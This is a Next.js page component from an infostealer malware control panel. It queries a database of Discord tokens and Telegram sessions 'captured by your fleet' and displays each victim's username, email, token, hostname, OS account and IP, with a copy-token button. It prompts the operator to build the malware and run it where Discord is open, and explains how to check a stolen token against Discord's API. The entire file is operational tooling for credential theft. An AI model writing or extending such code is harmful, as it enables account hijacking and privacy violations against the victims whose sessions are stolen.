import Link from "next/link";
import { Bot, MessagesSquare, ShieldCheck, Share2 } from "lucide-react";
import { requireUser } from "@/lib/auth-helpers";
import { db } from "@/lib/db";
import { dataOwnerId } from "@/lib/operator";
import { Badge } from "@/components/ui/badge";
import { Button } from "@/components/ui/button";
import { EmptyState } from "@/components/ui/empty-state";
import { CopyText } from "@/components/shared/copy-text";
import { formatDate } from "@/lib/utils";

export const metadata = { title: "Socials" };
export const dynamic = "force-dynamic";

export default async function SocialsPage({
  searchParams,
}: {
  searchParams: Promise<{ q?: string }>;
}) {
  const user = await requireUser();
  const { q } = await searchParams;
  const ownerId = await dataOwnerId();
  const search = (q ?? "").trim();
  const logs = await db.logEntry.findMany({
    where: {
      ownerId,
      category: "discord",
      ...(search
        ? {
            OR: [
              { session: { hostname: { contains: search, mode: "insensitive" } } },
              { data: { path: ["username"], string_contains: search } },
            ],
          }
        : {}),
    },
    include: { session: { select: { hostname: true, user: true, ip: true } } },
    orderBy: { createdAt: "desc" },
    take: 100,
  });
  const telegram = await db.logEntry.count({
    where: { ownerId, category: "hits", module: "apps.telegram" },
  });

  return (
    <div className="mx-auto max-w-[1200px]">
      <div className="mb-5 flex flex-wrap items-start justify-between gap-3">
        <div>
          <div className="mb-2 flex items-center gap-2 text-[10.5px] font-semibold uppercase tracking-[0.16em] text-faint">
            <Share2 className="size-3.5 text-emerald" /> Social sessions
          </div>
          <h1 className="text-[28px] font-bold tracking-[-0.03em] sm:text-h1">Socials</h1>
          <p className="mt-2 text-[12.5px] text-muted">
            Discord tokens and messenger sessions captured by your fleet.
          </p>
        </div>
        <div className="flex gap-2">
          <Badge variant="emerald" className="h-8 gap-1.5 px-3">
            <Bot className="size-3" /> {logs.length} Discord
          </Badge>
          <Badge variant="outline" className="h-8 gap-1.5 px-3">
            <MessagesSquare className="size-3" /> {telegram} Telegram
          </Badge>
        </div>
      </div>

      <form className="mb-3 flex gap-2 rounded-card border border-border bg-card p-2">
        <input name="q" defaultValue={search} placeholder="Search hostname or Discord userâ€¦" className="field h-8 flex-1" />
        <Button type="submit" variant="secondary" size="sm">Search</Button>
        {search ? <Button asChild variant="ghost" size="sm"><Link href="/socials">Reset</Link></Button> : null}
      </form>

      <div className="overflow-hidden rounded-card border border-border bg-card">
        <div className="flex items-center justify-between border-b border-border px-4 py-2.5">
          <h2 className="text-[10px] font-semibold uppercase tracking-[0.12em] text-muted">Discord tokens</h2>
          <Badge variant="emerald"><ShieldCheck className="size-2.5" /> valid format</Badge>
        </div>
        {logs.length === 0 ? (
          <EmptyState
            icon={Bot}
            title="No social sessions captured."
            description="Enable Discord Tokens in General Features, then run a fresh build on a machine with Discord open."
            action="Build"
            href="/build"
          />
        ) : (
          <div className="overflow-x-auto">
            <table className="table-dense w-full min-w-[820px]">
              <thead>
                <tr>
                  <th>Account</th>
                  <th>Token</th>
                  <th>Source</th>
                  <th>Client</th>
                  <th>IP</th>
                  <th>Captured</th>
                  <th className="text-right">Copy</th>
                </tr>
              </thead>
              <tbody>
                {logs.map((log) => {
                  const data = log.data as { token?: string; username?: string; source?: string; email?: string };
                  return (
                    <tr key={log.id}>
                      <td>
                        <div className="flex items-center gap-2">
                          <span className="grid size-6 place-items-center rounded-full bg-[#5865F2]/15 text-[9px] font-bold text-[#8B93FF]">
                            {(data.username ?? "D").slice(0, 1).toUpperCase()}
                          </span>
                          <div>
                            <div className="text-[11.5px] font-medium">{data.username || "unknown"}</div>
                            <div className="text-[9px] text-faint">{data.email || "no email"}</div>
                          </div>
                        </div>
                      </td>
                      <td>
                        <span className="block max-w-[240px] truncate font-mono text-[9.5px] text-muted">
                          {data.token ?? "â€”"}
                        </span>
                      </td>
                      <td className="text-[10px] text-faint">{data.source ?? "local storage"}</td>
                      <td className="text-[10.5px]">{log.session.hostname} <span className="text-faint">/ {log.session.user}</span></td>
                      <td className="font-mono text-[10px] text-muted">{log.session.ip}</td>
                      <td className="whitespace-nowrap text-[9.5px] text-faint">{formatDate(log.createdAt)}</td>
                      <td className="text-right">
                        {data.token ? <CopyText value={data.token} label="Copy Discord token" /> : null}
                      </td>
                    </tr>
                  );
                })}
              </tbody>
            </table>
          </div>
        )}
      </div>

      <div className="mt-4 rounded-card border border-border bg-[#0D1210] p-4 text-[10px] leading-5 text-muted">
        Tokens are captured from local storage after the browser module runs. Check validity by
        calling <code className="text-emerald">GET /api/v9/users/@me</code> with the token as the
        Authorization header. Discord may revoke a token when the password changes.
      </div>
    </div>
  );
}
